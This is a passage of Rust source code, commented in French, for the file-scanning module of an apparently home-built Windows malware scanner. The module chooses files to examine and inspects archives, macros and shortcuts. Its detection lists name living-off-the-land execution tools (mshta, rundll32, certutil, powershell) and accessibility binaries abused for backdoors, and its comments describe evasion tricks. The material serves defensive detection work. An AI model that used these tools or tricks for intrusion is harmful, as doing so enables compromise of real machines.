//! L'analyse : où regarder, quoi ouvrir, comment conclure.
//!
//! Le moteur est le nôtre. Chaque fichier ouvert passe devant les signatures (`sigs`), puis
//! devant les marques (`marks`) et les indices (`clues`) qui reconnaissent un programme
//! malveillant à ce qu'il sait faire, même inconnu. S'y ajoute l'examen de tout ce qui se
//! lance tout seul. L'antivirus du PC n'est consulté qu'en deuxième avis, sur les seuls
//! fichiers que nous signalons. Rien n'est modifié ici : l'analyse ne fait que lire.
//!
//! La vitesse vient de trois choses : n'ouvrir que ce qui peut porter du code, ne jamais
//! rouvrir un fichier déjà jugé qui n'a pas changé, et ne dépendre de personne pour juger.

use crate::base::{Bases, Root};
use crate::clues::{self, Body, Clue, Level, Sort, clue, trick};
use crate::disk::{self, HIDDEN, REMOTE, SYSTEM, from_wide};
use crate::engine::{Line, MOST, Verdict};
use crate::files::Sha;
use crate::format::{DAY, now};
use crate::guard::{self, Shield};
use crate::launch::{self, Entry, Origin};
use crate::marks::{Hits, Kind};
use crate::memo::Memo;
use crate::sigs::{self, Known, Reader};
use crate::system::{self, Drive, same};
use crate::trust::{Sign, Trust, Trusts};
use crate::vault::{self, Vault};
use crate::{lnk, office, pe, zip};
use std::collections::{HashMap, HashSet};
use std::io::{Read, Seek, SeekFrom};
use std::path::{Path, PathBuf};
use std::sync::Mutex;
use std::sync::atomic::{AtomicBool, AtomicU8, AtomicU32, AtomicU64, Ordering};
use std::thread::ThreadId;
use std::time::{Duration, Instant};

#[derive(Clone, Debug, Default, PartialEq)]
pub enum Plan {
    /// Là où les virus arrivent et s'accrochent.
    #[default]
    Quick,
    /// Tous les disques.
    Full,
    Folder(PathBuf),
}

/// Ce que l'utilisateur a réglé.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct Options {
    /// Demander aussi son avis à l'antivirus du PC, sur les seuls fichiers que nous signalons.
    pub second: bool,
    /// Tout relire, même ce qui a déjà été vérifié et n'a pas changé depuis.
    pub again: bool,
}

impl Default for Options {
    fn default() -> Self {
        Options { second: true, again: false }
    }
}

/// Avancement, lu par l'interface pendant que l'analyse tourne.
#[derive(Default)]
pub struct Progress {
    /// 1 : protections. 2 : ce qui se lance tout seul. 3 : programmes ouverts. 4 : fichiers.
    pub stage: AtomicU8,
    /// Fichiers croisés.
    pub seen: AtomicU64,
    /// Fichiers ouverts et examinés.
    pub checked: AtomicU64,
    pub bytes: AtomicU64,
    pub found: AtomicU64,
    /// Dossier en cours.
    pub place: Mutex<String>,
    /// Fichiers en cours d'examen : le fil qui s'en charge, le fichier, sa taille, le début.
    busy: Mutex<Vec<(ThreadId, PathBuf, u64, Instant)>>,
}

/// Un fichier annoncé à l'interface tant que son examen dure.
struct Busy<'a>(&'a Progress);

impl Drop for Busy<'_> {
    fn drop(&mut self) {
        let me = std::thread::current().id();
        self.0.busy.lock().unwrap_or_else(|e| e.into_inner()).retain(|b| b.0 != me);
    }
}

impl Progress {
    fn enter(&self, path: &Path, size: u64) -> Busy<'_> {
        self.busy.lock().unwrap_or_else(|e| e.into_inner()).push((std::thread::current().id(), path.into(), size, Instant::now()));
        Busy(self)
    }

    /// Le fichier sur lequel l'analyse attend depuis le plus longtemps : chemin, taille, secondes.
    pub fn slowest(&self) -> Option<(PathBuf, u64, f32)> {
        let busy = self.busy.lock().unwrap_or_else(|e| e.into_inner());
        busy.iter().min_by_key(|b| b.3).map(|b| (b.1.clone(), b.2, b.3.elapsed().as_secs_f32()))
    }
}

/// Le genre d'endroit où se trouve un fichier.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Place {
    Windows,
    /// « Program Files » : y écrire demande un administrateur.
    Programs,
    Temp,
    Startup,
    /// Téléchargements, Bureau, Documents, clé USB, racine d'un disque : là où un fichier arrive.
    Delivery,
    /// Images, Vidéos, Musique.
    Media,
    /// AppData, ProgramData.
    Data,
    /// Corbeille.
    Bin,
    Other,
}

impl Place {
    /// N'importe quel programme peut y écrire sans rien demander.
    pub fn loose(self) -> bool {
        !matches!(self, Place::Windows | Place::Programs)
    }

    fn delivered(self) -> bool {
        matches!(self, Place::Delivery | Place::Temp | Place::Startup | Place::Bin)
    }
}

/// Les dossiers connus de ce PC, en minuscules, pour classer un chemin d'un coup d'œil.
pub struct Places {
    list: Vec<(String, Place)>,
}

fn key(path: &Path) -> String {
    let mut k = path.to_string_lossy().to_lowercase().replace('/', "\\");
    if !k.ends_with('\\') {
        k.push('\\');
    }
    k
}

impl Places {
    pub fn of(bases: &Bases, drives: &[Drive]) -> Places {
        let mut list = Vec::new();
        let mut add = |paths: Vec<PathBuf>, place| list.extend(paths.into_iter().filter(|p| p.is_absolute()).map(|p| (key(&p), place)));
        // Du plus précis au plus large : le premier qui correspond l'emporte.
        add(bases.of(Root::Roaming).iter().chain(&bases.of(Root::Data)).map(|d| d.join(r"Microsoft\Windows\Start Menu\Programs\Startup")).collect(), Place::Startup);
        add(bases.of(Root::Temp), Place::Temp);
        add(bases.of(Root::Windows).iter().map(|w| w.join("Temp")).collect(), Place::Temp);
        add(bases.folders.iter().take(3).cloned().collect(), Place::Delivery);
        add(bases.folders.iter().skip(3).cloned().collect(), Place::Media);
        add([Root::Local, Root::Roaming, Root::Low, Root::Data].iter().flat_map(|r| bases.of(*r)).collect(), Place::Data);
        add(bases.of(Root::Windows), Place::Windows);
        if let Some(root) = &bases.trial {
            add(vec![root.join("Programmes")], Place::Programs);
        } else {
            let env = |name: &str| std::env::var_os(name).map(PathBuf::from);
            add(["ProgramFiles", "ProgramFiles(x86)", "ProgramW6432"].iter().filter_map(|n| env(n)).collect(), Place::Programs);
            add(env("PUBLIC").into_iter().collect(), Place::Delivery);
            // Clé USB ou disque d'un autre format : tout ce qui s'y trouve vient d'ailleurs.
            add(drives.iter().filter(|d| !d.local).map(Drive::root).collect(), Place::Delivery);
        }
        Places { list }
    }

    /// Genre d'endroit des fichiers rangés directement dans `dir`.
    pub fn of_dir(&self, dir: &Path) -> Place {
        let k = key(dir);
        if k.contains("\\$recycle.bin\\") {
            return Place::Bin;
        }
        if let Some(found) = self.list.iter().find(|(prefix, _)| k.starts_with(prefix.as_str())) {
            return found.1;
        }
        // À la racine d'un disque : un fichier posé là n'appartient à aucun programme.
        if dir.parent().is_none() { Place::Delivery } else { Place::Other }
    }

    pub fn find(&self, file: &Path) -> Place {
        file.parent().map_or(Place::Other, |d| self.of_dir(d))
    }
}

#[derive(Clone, Debug, PartialEq)]
pub struct Finding {
    pub level: Level,
    pub score: u32,
    pub title: String,
    /// Fichier en cause, s'il y en a un.
    pub path: Option<PathBuf>,
    pub reasons: Vec<String>,
    pub sign: Option<Sign>,
    pub size: u64,
    pub modified: i64,
    /// Empreinte SHA-256 du fichier : son identité pour les sites d'analyse.
    pub sha: String,
    /// Site d'où Windows dit qu'il a été téléchargé.
    pub source: String,
    /// Ce qui le lance tout seul : d'où, sous quel nom, avec quelle commande.
    pub launch: Option<(Origin, String, String)>,
    pub running: bool,
    /// Réglage détourné, et où il se trouve.
    pub rule: Option<(&'static str, String)>,
    /// Le réglage peut être remis d'origine ; `true` : par un administrateur.
    pub fix: Option<bool>,
    /// Nom sous lequel l'utilisateur peut le déclarer sûr.
    pub key: String,
}

#[derive(Clone, Debug, Default, PartialEq)]
pub struct Report {
    pub plan: Plan,
    pub shields: Vec<Shield>,
    /// Nombre de signatures chargées. Zéro : la liste n'a pas pu être lue.
    pub signatures: usize,
    /// Nom de l'antivirus du PC, à qui un deuxième avis est demandé.
    pub engine: String,
    /// Le deuxième avis était demandé dans les réglages.
    pub second: bool,
    /// Fichiers que nous avons signalés et montrés à l'antivirus du PC, et combien il en a reconnus.
    pub asked: u64,
    pub agreed: u64,
    /// L'antivirus du PC n'a pas répondu quand on lui a demandé son avis.
    pub mute: bool,
    pub findings: Vec<Finding>,
    pub seen: u64,
    pub checked: u64,
    pub bytes: u64,
    /// Lancements automatiques et programmes ouverts examinés.
    pub launches: usize,
    pub running: usize,
    /// Fichiers que Windows n'a pas laissé lire.
    pub unread: u64,
    /// Fichiers trop longs à passer devant les signatures : jugés sur nos seuls indices.
    pub slow: u64,
    /// Fichiers déjà vérifiés, inchangés depuis, que l'analyse n'a pas rouverts.
    pub kept: u64,
    /// Éléments que l'utilisateur avait déclarés sûrs.
    pub ignored: u64,
    pub seconds: f32,
    pub stopped: bool,
    pub when: i64,
}

impl Report {
    pub fn count(&self, level: Level) -> usize {
        self.findings.iter().filter(|f| f.level == level).count()
    }
}

/// Programmes d'accessibilité et de défense : en remplacer un ouvre une porte dérobée ou désarme le PC.
fn gates() -> [&'static str; 14] {
    use crate::word;
    [
        "sethc.exe", "utilman.exe", "osk.exe", "magnify.exe", "narrator.exe", "displayswitch.exe", "atbroker.exe", word!("msmpeng.exe"), word!("mpcmdrun.exe"),
        word!("securityhealthservice.exe"), "smartscreen.exe", word!("msascuil.exe"), "mrt.exe", "regedit.exe",
    ]
}
/// Outils de Windows qui exécutent ce qu'on leur donne.
const RUNNERS: [&str; 12] = ["cmd", "powershell", "pwsh", "wscript", "cscript", "mshta", "rundll32", "regsvr32", "msiexec", "conhost", "forfiles", "certutil"];
/// Dossiers des logiciels frères : même auteur, même installeur, pas de signature d'éditeur.
/// Ils sont reconnus à leur inscription dans les applications installées de l'utilisateur.
/// Seuls les indices les plus faibles leur sont épargnés : le moteur les examine comme les autres.
fn siblings(bases: &Bases) -> Vec<String> {
    let Ok(root) = bases.key(false, r"Software\Microsoft\Windows\CurrentVersion\Uninstall") else { return Vec::new() };
    let homes: Vec<String> = bases.of(Root::Local).iter().map(|l| key(&l.join("Programs"))).collect();
    let sibling = |id: String| {
        let k = root.open_subkey(&id).ok()?;
        let text = |name: &str| k.get_value::<String, _>(name).unwrap_or_default();
        let dir = key(Path::new(text("InstallLocation").trim().trim_matches('"')));
        (text("Publisher").trim() == env!("CARGO_PKG_AUTHORS") && homes.iter().any(|h| dir.len() > h.len() && dir.starts_with(h.as_str()))).then_some(dir)
    };
    root.enum_keys().flatten().filter_map(sibling).collect()
}

/// Un fichier croisé pendant le parcours.
struct Seen<'a> {
    path: &'a Path,
    size: u64,
    attrs: u32,
    modified: i64,
    place: Place,
}

/// Ce qu'un fichier dit de lui-même, quel que soit ce qui le lance.
#[derive(Clone)]
struct Facts {
    /// Ce que nos signatures ont reconnu.
    known: Vec<Known>,
    /// Le deuxième avis, s'il a été demandé.
    second: Option<Verdict>,
    /// L'antivirus a refusé de laisser lire le fichier.
    blocked: bool,
    /// Archive dont un des fichiers est reconnu pour de bon par une signature.
    carries: bool,
    /// Passé en entier devant les signatures.
    whole: bool,
    clues: Vec<Clue>,
    sign: Option<Sign>,
    program: bool,
    sha: String,
    source: String,
    size: u64,
    modified: i64,
    place: Place,
}

/// De quoi travailler pour un fil : son lecteur de signatures, ses tampons de lecture, et sa
/// ligne vers l'antivirus du PC, ouverte seulement s'il faut un deuxième avis.
struct Hand {
    reader: Option<Reader>,
    line: Option<Line>,
    data: Vec<u8>,
    tail: Vec<u8>,
}

/// Ce qu'a donné l'examen d'un fichier.
enum Look {
    /// Pas pu le lire.
    Unread,
    /// Lu : ce n'est pas un fichier qui peut porter du code.
    Nothing,
    Facts(Facts),
}

impl Look {
    fn facts(self) -> Option<Facts> {
        match self {
            Look::Facts(facts) => Some(facts),
            _ => None,
        }
    }
}

/// Un fichier retenu pendant la lecture d'un dossier : nom, taille, attributs, date.
type Item = (PathBuf, u64, u32, i64);

enum Job {
    /// Un dossier à lire.
    Dir {
        dir: PathBuf,
        deep: bool,
        /// Dans un dossier de bibliothèques de développeur : ses milliers de .js ne sont pas des scripts Windows.
        modules: bool,
    },
    /// Quelques fichiers d'un même dossier à examiner : n'importe quel fil peut s'en charger.
    Batch { dir: std::sync::Arc<PathBuf>, place: Place, files: Vec<Item> },
}

/// Fichiers examinés d'une traite par un fil. Petit, pour qu'un gros dossier occupe tous les fils.
const BATCH: usize = 8;
/// Temps laissé à l'antivirus du PC pour donner son avis sur un fichier.
const PATIENCE: Duration = Duration::from_secs(30);
/// Autant de fichiers de suite sans réponse : il ne répond plus, on finit sans lui.
const GONE: u32 = 3;
/// Au-delà de `MOST`, la fin d'un fichier est lue aussi : c'est là que se rangent ce qu'un
/// installeur transporte, la table d'un programme Python emballé et la liste d'une archive.
const TAIL: usize = 4 << 20;
/// Ce qu'on accepte de déballer, en mémoire, d'une seule archive.
const INSIDE: usize = 64 << 20;
/// Programmes, scripts, raccourcis et documents examinés dans une archive, et classes lues dans
/// une archive Java.
const CARRIED: usize = 24;
const CLASSES: usize = 8000;
/// Texte de macros lu dans un document.
const MACROS: usize = 4 << 20;
/// Images de disque : leurs fichiers y sont rangés tels quels.
const IMAGES: [&str; 4] = ["iso", "img", "vhd", "vhdx"];

struct Judge<'a> {
    bases: &'a Bases,
    places: Places,
    trusts: Trusts,
    trusted: HashSet<String>,
    siblings: Vec<String>,
    antivirus: String,
    options: Options,
    quick: bool,
    /// Le dossier a été choisi exprès : tout y est ouvert.
    chosen: bool,
    patience: Duration,
    avoid: Vec<PathBuf>,
    progress: &'a Progress,
    stop: &'a AtomicBool,
    unread: AtomicU64,
    ignored: AtomicU64,
    slow: AtomicU64,
    kept: AtomicU64,
    asked: AtomicU64,
    agreed: AtomicU64,
    memo: Memo,
    /// Fichiers de suite restés sans réponse de l'antivirus du PC.
    lost: AtomicU32,
    known: Mutex<HashMap<String, Option<Facts>>>,
    hands: Vec<Mutex<Option<Hand>>>,
}

/// Lit le début d'un fichier dans un tampon réutilisé et, s'il est trop gros pour être lu
/// en entier, sa fin dans un second.
fn read(path: &Path, size: u64, most: usize, data: &mut Vec<u8>, tail: &mut Vec<u8>) -> std::io::Result<()> {
    data.clear();
    tail.clear();
    data.reserve((size as usize).min(most));
    let mut file = vault::open(path)?;
    (&mut file).take(most as u64).read_to_end(data)?;
    if most == MOST && size > MOST as u64 {
        file.seek(SeekFrom::Start(size.saturating_sub(TAIL as u64).max(MOST as u64)))?;
        file.take(TAIL as u64).read_to_end(tail)?;
    }
    Ok(())
}

/// Texte d'un script, qu'il soit écrit sur un ou deux octets par lettre.
fn text(d: &[u8]) -> String {
    let d = &d[..d.len().min(2 << 20)];
    if d.starts_with(&[0xFF, 0xFE]) || (d.len() >= 4 && d[1] == 0 && d[3] == 0) {
        String::from_utf16_lossy(&d.chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect::<Vec<_>>())
    } else {
        String::from_utf8_lossy(d).into_owned()
    }
}

/// Met un indice au compte d'un fichier transporté dans une archive.
fn inside(name: &str, c: Clue) -> Clue {
    let mut text = c.text.chars();
    let first: String = text.next().map(|f| f.to_lowercase().collect()).unwrap_or_default();
    Clue { text: format!("Contient « {name} » : {first}{}", text.as_str()), ..c }
}

/// Ce que lance un raccourci. `came` : la phrase à dire s'il lance un outil de commande alors
/// qu'il vient d'ailleurs (internet, une archive).
fn link_clues(link: &lnk::Link, came: Option<&str>) -> Vec<Clue> {
    let command = format!("\"{}\" {}", link.target, link.args);
    let mut inside = clues::command(&command);
    let runner = RUNNERS.contains(&clues::tool(&link.target).as_str());
    if link.args.chars().filter(|c| c.is_whitespace()).count() >= 100 {
        inside.push(trick(40, "Ses vrais arguments sont repoussés derrière des centaines d'espaces, pour ne pas apparaître dans ses propriétés"));
    }
    if let (true, Some(came)) = (runner, came) {
        inside.push(clue(30, came));
    }
    if runner && link.minimized && !inside.is_empty() {
        inside.push(clue(10, "S'ouvre réduit, pour que sa fenêtre ne se voie pas"));
    }
    // Un script d'installation peut télécharger et lancer ; un raccourci n'a aucune raison
    // honnête de réunir autant de manœuvres. Là, elles comptent toutes comme des tromperies.
    if runner && inside.iter().map(|c| c.weight).sum::<u32>() >= clues::SUSPECT {
        inside.iter_mut().for_each(|c| c.trick = true);
    }
    inside
}

/// Ce que le texte des macros d'un document laisse voir.
fn macro_clues(text: &[u8]) -> Vec<Clue> {
    if text.is_empty() {
        return Vec::new();
    }
    let mut out = clues::macros(&Hits::of(text));
    // Les commandes qu'une macro passe à Windows se jugent comme celles d'un script. Les
    // indices faibles sont laissés : une macro honnête écrit elle aussi lettre par lettre.
    for c in clues::script(&String::from_utf8_lossy(&text[..text.len().min(2 << 20)])) {
        if c.weight >= 30 && !out.iter().any(|o| o.text == c.text) {
            out.push(c);
        }
    }
    out
}

/// D'où Windows dit que le fichier vient : (venu d'internet, site).
fn zone(path: &Path) -> (bool, String) {
    let mut name = path.as_os_str().to_owned();
    name.push(":Zone.Identifier");
    let Ok(bytes) = std::fs::read(&name) else { return (false, String::new()) };
    let text = String::from_utf8_lossy(&bytes[..bytes.len().min(4096)]).into_owned();
    let get = |key: &str| text.lines().find_map(|l| l.trim().strip_prefix(key));
    let web = get("ZoneId=").is_some_and(|z| matches!(z.trim(), "3" | "4"));
    let site = get("HostUrl=").or_else(|| get("ReferrerUrl=")).and_then(|u| u.split("://").nth(1)).map(|u| u.split(['/', ':', '?']).next().unwrap_or("").to_owned());
    (web, site.unwrap_or_default())
}

fn sha_of(data: &[u8]) -> String {
    Sha::new().filter(|s| s.feed(data)).and_then(Sha::end).map(|h| vault::hex(&h)).unwrap_or_default()
}

fn sorted(mut clues: Vec<Clue>) -> Vec<String> {
    clues.sort_by(|a, b| b.weight.cmp(&a.weight));
    let mut out: Vec<String> = Vec::new();
    for c in clues {
        if !out.contains(&c.text) {
            out.push(c.text);
        }
    }
    out
}

impl Judge<'_> {
    fn stopped(&self) -> bool {
        self.stop.load(Ordering::Relaxed)
    }

    fn sibling(&self, path: &Path) -> bool {
        let k = key(path);
        self.siblings.iter().any(|s| k.starts_with(s.as_str()))
    }

    /// Prête au fil `id` ses outils.
    fn with<R>(&self, id: usize, work: impl FnOnce(&mut Hand) -> R) -> R {
        let mut slot = self.hands[id % self.hands.len()].lock().unwrap_or_else(|e| e.into_inner());
        let hand = slot.get_or_insert_with(|| Hand { reader: Reader::open(), line: None, data: Vec::new(), tail: Vec::new() });
        let out = work(hand);
        // Un très gros fichier ne doit pas laisser derrière lui un tampon géant.
        if hand.data.capacity() > 8 << 20 {
            hand.data = Vec::new();
        }
        if hand.tail.capacity() > 1 << 20 {
            hand.tail = Vec::new();
        }
        out
    }

    /// Faut-il ouvrir ce fichier ? Décidé sur son nom seul, sans le toucher.
    fn wanted(&self, name: &str, size: u64, recent: bool, place: Place, modules: bool) -> bool {
        if size == 0 {
            return false;
        }
        let ext = clues::extension(name);
        // Une analyse rapide laisse les vieux documents : ils étaient déjà là aux analyses d'avant.
        let fresh = !self.quick || recent;
        match clues::sort(&ext) {
            Sort::Program => true,
            // Les scripts de développeur traînent par milliers dans les dossiers de code : seuls
            // ceux qui viennent d'arriver sont regardés.
            Sort::Script => !clues::CODE.contains(&ext.as_str()) || (place.delivered() && !modules),
            Sort::Link => place.delivered(),
            Sort::Page => place.delivered() && fresh && !modules,
            Sort::Archive | Sort::Office => match place {
                _ if self.chosen => true,
                p if p.delivered() => fresh,
                // Les caches d'installeurs gardent des milliers de vieilles archives, que le moteur
                // met parfois plus d'une minute à déballer : seules les récentes y sont ouvertes.
                Place::Data => !self.quick && recent,
                p => p.loose() && !self.quick,
            },
            Sort::Plain | Sort::Other => place.delivered() && fresh && size >= 1024 && !modules,
        }
    }

    /// Juge ce qu'une archive transporte, sans rien déballer sur le disque. Rend les indices, et
    /// dit si un des fichiers transportés est reconnu pour de bon par une signature.
    fn carried(&self, reader: &mut Option<Reader>, view: zip::View, ext: &str, place: Place, close: bool) -> (Vec<Clue>, bool) {
        let Some(entries) = zip::list(view) else { return (Vec::new(), false) };
        let mut out: Vec<Clue> = Vec::new();
        let files: Vec<&zip::Entry> = entries.iter().filter(|e| !e.is_dir()).collect();
        let named = |name: &str| files.iter().any(|e| e.name.eq_ignore_ascii_case(name));
        let (document, java) = (named("[Content_Types].xml"), ext == "jar" || named("META-INF/MANIFEST.MF"));
        if document {
            // Document Office récent : ses macros sont rangées dans un fichier à part.
            for e in files.iter().filter(|e| e.short().eq_ignore_ascii_case("vbaProject.bin")).take(2) {
                if let Some(project) = zip::open(view, e, 16 << 20) {
                    out.extend(macro_clues(&office::macros(&project, MACROS)));
                }
            }
            return (out, false);
        }
        if !java {
            // Ce qui se lancerait d'un double-clic une fois l'archive ouverte.
            let runs: Vec<&zip::Entry> = files.iter().copied().filter(|e| clues::opens(&clues::extension(e.short()))).collect();
            if let Some((e, c)) = runs.iter().take(500).find_map(|e| clues::name(e.short()).into_iter().next().map(|c| (e, c))) {
                out.push(inside(e.short(), c));
            }
            if place.delivered() || close {
                if let Some(e) = runs.iter().find(|e| e.locked) {
                    out.push(clue(30, format!("Protégée par un mot de passe, avec un programme dedans (« {} ») : aucun antivirus ne peut y regarder. C'est la forme habituelle des faux logiciels gratuits", e.short())));
                }
                if let ([e], 1..=3) = (runs.as_slice(), files.len()) {
                    let what = match clues::sort(&clues::extension(e.short())) {
                        Sort::Link => Some("raccourci"),
                        Sort::Script => Some("script"),
                        _ => None,
                    };
                    if let Some(what) = what {
                        out.push(clue(35, format!("Ne contient qu'un {what} (« {} »), pas le document attendu : la forme habituelle d'un piège envoyé par message", e.short())));
                    }
                }
            }
        }
        // Le contenu n'est déballé que là où n'importe quel programme peut écrire : ce qui est
        // installé dans Windows ou « Program Files » n'est pas arrivé par un téléchargement.
        if !(place.loose() || close) {
            return (out, false);
        }
        let mut budget = INSIDE;
        let mut sure = false;
        // Les programmes d'abord, puis les scripts, puis les raccourcis et les documents à macro :
        // ce qu'une archive piégée transporte le plus souvent. Les scripts de développeur (.js,
        // .py) seulement dans une petite archive : un site web en transporte des milliers.
        let wanted = |e: &&zip::Entry, turn: u8| {
            let ext = clues::extension(e.short());
            match clues::sort(&ext) {
                Sort::Program => turn == 0,
                Sort::Script => turn == 1 && (!clues::CODE.contains(&ext.as_str()) || files.len() <= 20),
                Sort::Link => turn == 2,
                Sort::Office => turn == 2 && ext != "pdf",
                _ => false,
            }
        };
        let chosen: Vec<&zip::Entry> = (0..3u8).flat_map(|turn| files.iter().filter(move |e| wanted(e, turn))).copied().take(CARRIED).collect();
        // Un seul fichier transporté est retenu, le pire : additionner les petits indices de
        // dix programmes honnêtes ferait une fausse alerte.
        let mut worst: (u32, Vec<Clue>, &str) = (0, Vec::new(), "");
        for e in chosen {
            if budget == 0 || self.stopped() {
                break;
            }
            let Some(data) = zip::open(view, e, MOST.min(budget)) else { continue };
            budget -= data.len().min(budget);
            self.progress.bytes.fetch_add(data.len() as u64, Ordering::Relaxed);
            let sort = clues::sort(&clues::extension(e.short()));
            let mut found = Vec::new();
            // Les signatures valent pour tout ce qui est déballé, programme ou non.
            if let Some(Some(known)) = reader.as_mut().map(|r| r.read(&data)) {
                sure |= known.iter().any(Known::deadly);
                found.extend(known.iter().map(|k| clues::known(k, true)));
            }
            if pe::is_program(&data) || sort == Sort::Program {
                let parsed = pe::parse(&data, e.size);
                if let Some(parsed) = &parsed {
                    found.extend(clues::program(parsed, e.size));
                }
                found.extend(clues::content(&Hits::of(&data), Body::Program { dotnet: parsed.is_some_and(|p| p.dotnet) }));
            } else if sort == Sort::Link {
                if let Some(link) = lnk::parse(&data) {
                    found.extend(link_clues(&link, Some("Raccourci rangé dans une archive, qui lance un outil de commande au lieu d'ouvrir un document")));
                }
            } else if sort == Sort::Office {
                // Document récent : une archive dans l'archive, avec ses macros dans un fichier à part.
                let project = data.starts_with(b"PK\x03\x04").then(|| zip::View::whole(&data)).and_then(|doc| {
                    let all = zip::list(doc)?;
                    let part = all.iter().find(|p| p.short().eq_ignore_ascii_case("vbaProject.bin"))?;
                    zip::open(doc, part, 16 << 20)
                });
                found.extend(macro_clues(&office::macros(project.as_deref().unwrap_or(&data), MACROS)));
                found.extend(clues::content(&Hits::of(&data), Body::Document));
            } else {
                found.extend(clues::script(&text(&data)));
                found.extend(clues::content(&Hits::of(&data), Body::Script));
            }
            // Un programme déballé n'a pas de signature d'éditeur à montrer : il lui faut plus
            // d'indices qu'à un raccourci ou un document pour être signalé.
            let floor = if matches!(sort, Sort::Link | Sort::Office) { clues::CHECK } else { clues::SUSPECT };
            let weight = clues::rate(&found, Trust::Unsigned);
            if weight >= floor && weight > worst.0 {
                worst = (weight, found, e.short());
            }
        }
        out.extend(worst.1.into_iter().map(|c| inside(worst.2, c)));
        if java {
            // Le code d'une archive Java : toutes ses classes, lues comme un seul programme.
            let mut hits = Hits::default();
            for e in files.iter().filter(|e| e.name.ends_with(".class")).take(CLASSES) {
                if budget == 0 || self.stopped() {
                    break;
                }
                if let Some(data) = zip::open(view, e, (4 << 20).min(budget)) {
                    budget -= data.len().min(budget);
                    hits.read(&data);
                }
            }
            out.extend(clues::content(&hits, Body::Classes));
        }
        (out, sure)
    }

    /// Demande un deuxième avis à l'antivirus du PC. `None` : pas demandé, analyse arrêtée,
    /// ou il n'a pas répondu ; dans ce dernier cas `data` est vide.
    fn ask(&self, line: &mut Option<Line>, data: &mut Vec<u8>, path: &Path) -> Option<Verdict> {
        // S'il ne répond plus du tout, on ne l'attend plus.
        if !self.options.second || self.stopped() || self.lost.load(Ordering::Relaxed) >= GONE {
            return None;
        }
        let line = line.get_or_insert_with(|| Line::open(self.bases.trial.is_some()));
        let verdict = line.check(data, path, self.patience, self.stop);
        match verdict {
            Some(v) => {
                self.lost.store(0, Ordering::Relaxed);
                self.asked.fetch_add(1, Ordering::Relaxed);
                if v == Verdict::Bad {
                    self.agreed.fetch_add(1, Ordering::Relaxed);
                }
            }
            None if self.stopped() => {}
            None => {
                self.lost.fetch_add(1, Ordering::Relaxed);
            }
        }
        verdict.filter(|v| *v != Verdict::Unknown)
    }

    /// Examine un fichier, sans qu'un fichier tordu puisse arrêter l'analyse : un virus est
    /// souvent un fichier abîmé exprès. Si sa lecture fait planter un de nos lecteurs, il est
    /// compté comme illisible et l'analyse continue.
    fn facts(&self, hand: &mut Hand, f: &Seen, close: bool) -> Look {
        match std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| self.examine(hand, f, close))) {
            Ok(look) => look,
            Err(_) => {
                // Les outils de ce fil sont peut-être restés dans un drôle d'état : on les refait.
                *hand = Hand { reader: Reader::open(), line: None, data: Vec::new(), tail: Vec::new() };
                self.unread.fetch_add(1, Ordering::Relaxed);
                Look::Unread
            }
        }
    }

    /// Lit un fichier, y cherche signatures et marques, relève ses indices. `close` : regardé
    /// de près, parce qu'il se lance tout seul ou tourne en ce moment.
    fn examine(&self, hand: &mut Hand, f: &Seen, close: bool) -> Look {
        let Some(name) = f.path.file_name().map(|n| n.to_string_lossy().into_owned()) else { return Look::Unread };
        let ext = clues::extension(&name);
        #[cfg(test)]
        assert!(name != "lecteur-plante.exe", "essai : un fichier qui fait planter la lecture");
        let sort = clues::sort(&ext);
        let mut facts = Facts { known: Vec::new(), second: None, blocked: false, carries: false, whole: true, clues: Vec::new(), sign: None, program: false, sha: String::new(), source: String::new(), size: f.size, modified: f.modified, place: f.place };
        let sniff = !close && matches!(sort, Sort::Plain | Sort::Other);
        let _busy = self.progress.enter(f.path, f.size);
        let Hand { reader, line, data, tail } = hand;
        let mut got = read(f.path, f.size, if sniff { 4096 } else { MOST }, data, tail);
        if got.is_ok() && sniff {
            if !pe::is_program(data) {
                return Look::Nothing;
            }
            got = read(f.path, f.size, MOST, data, tail);
        }
        if let Err(e) = got {
            // 225 et 226 : l'antivirus du PC connaît ce fichier et interdit de l'ouvrir.
            if matches!(e.raw_os_error(), Some(225) | Some(226)) {
                facts.blocked = true;
                return Look::Facts(facts);
            }
            self.unread.fetch_add(1, Ordering::Relaxed);
            return Look::Unread;
        }
        self.progress.checked.fetch_add(1, Ordering::Relaxed);
        self.progress.bytes.fetch_add((data.len() + tail.len()) as u64, Ordering::Relaxed);
        // Les signatures : ce que les chercheurs connaissent déjà.
        match reader.as_mut().map(|r| r.read(data)) {
            Some(Some(known)) => facts.known = known,
            Some(None) => {
                self.slow.fetch_add(1, Ordering::Relaxed);
                facts.whole = false;
            }
            None => facts.whole = false,
        }
        if self.stopped() {
            return Look::Unread;
        }
        // Les marques : ce que le contenu laisse voir de ce qu'il sait faire.
        let mut hits = Hits::of(data);
        hits.read(tail);
        let is_pe = pe::is_program(data);
        facts.program = sort == Sort::Program || is_pe;
        let mut found = clues::name(&name);
        let hidden = f.attrs & (HIDDEN | SYSTEM) == HIDDEN | SYSTEM;
        if is_pe && sort != Sort::Program && ext != "tmp" && sort != Sort::Other {
            found.push(trick(55, format!("C'est un programme, caché derrière une extension de fichier ordinaire (.{ext})")));
        }
        // Les logiciels frères ne sont épargnés que des indices les plus faibles.
        let sibling = self.sibling(f.path);
        // Lancé comme une commande sans en porter l'extension : c'est un script déguisé.
        let disguised = close && !is_pe && matches!(sort, Sort::Plain | Sort::Other);
        let mut body = match sort {
            Sort::Script => Body::Script,
            Sort::Office => Body::Document,
            Sort::Page => Body::Page,
            _ if disguised => Body::Script,
            _ => Body::Other,
        };
        if facts.program {
            let parsed = pe::parse(data, f.size);
            body = Body::Program { dotnet: parsed.as_ref().is_some_and(|p| p.dotnet) };
            if let Some(parsed) = parsed {
                found.extend(clues::program(&parsed, f.size).into_iter().filter(|c| c.weight > 12 || !sibling));
            }
            if hidden && f.place.loose() {
                found.push(clue(25, "Caché comme un fichier de Windows, alors qu'il n'en est pas un"));
            }
        }
        // Images natives de .NET : des copies, compilées par Windows, de programmes jugés ailleurs.
        let low = name.to_lowercase();
        let image = f.place == Place::Windows && (low.ends_with(".ni.dll") || low.ends_with(".ni.exe"));
        if !image {
            found.extend(clues::content(&hits, body).into_iter().filter(|c| c.weight > 12 || !sibling));
        }
        if (facts.program || sort == Sort::Script) && clues::RARE.contains(&ext.as_str()) && matches!(f.place, Place::Delivery | Place::Temp | Place::Bin) {
